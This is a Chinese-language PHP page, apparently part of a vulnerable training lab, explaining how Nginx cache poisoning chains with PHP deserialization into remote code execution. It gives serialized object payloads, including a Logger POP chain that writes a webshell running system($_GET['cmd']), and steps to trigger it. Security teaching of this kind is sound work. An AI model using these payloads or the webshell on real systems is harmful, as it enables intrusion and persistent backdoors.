<?php session_start(); ?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+🧩 缓存投毒→反序列化RCE</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#9944ff;border-bottom:2px solid #9944ff;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #9944ff;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 🧩 缓存投毒 → 反序列化RCE</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>利用Nginx缓存了包含反序列化Payload的POST/GET请求响应。攻击者只需提交一次恶意序列化数据，Nginx将包含RCE结果的响应缓存，后续访问自动触发。</p>
    </div>

    <div class="exploit">
        <h3>💥 攻击步骤</h3>
        <pre>
# ===== 基础: 单个反序列化RCE =====
# 在 /deserialize/ 页面中，粘贴RCE类的序列化payload
# O:3:"RCE":1:{s:3:"cmd";s:2:"id";}
# 提交后执行 id 命令 → 返回: uid=1000(wyy) gid=1000(wyy)

# ===== 缓存投毒版: 持久化RCE =====
# 场景: 通过GET参数传递序列化数据，让Nginx缓存

# 前提: Nginx缓存了包含反序列化结果的页面
# 攻击者构造一个URL:

# 1. 在 /deserialize/ 中POST提交payload
# 2. Nginx缓存POST的响应页面（漏洞配置）
# 3. 后续用户通过GET访问相同的缓存键时，看到的是包含"id"命令结果的页面
# 4. 这实际上暴露了系统信息（用户名、路径等）


# ===== 高级利用: POP链 + 缓存 =====
# 构造复杂的对象链触发文件写入

# 1. 使用Logger类的序列化payload写入WebShell
# O:6:"Logger":2:{s:8:"log_file";s:60:"/var/www/.../webshell.php";s:8:"log_data";s:28:"[PHP_CODE] system(\$_GET['cmd']); [/PHP_CODE]";}

# 2. 提交 → Logger.__destruct() 写入webshell
# 3. Nginx缓存了"写入成功"的页面
# 4. 缓存清除前，所有人知道后门已植入
# 5. 访问 webshell.php?cmd=whoami 验证RCE</pre>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../deserialize/" style="color:#ffaa00;">→ 前往反序列化模块</a></p>
</div>
</body>
</html>
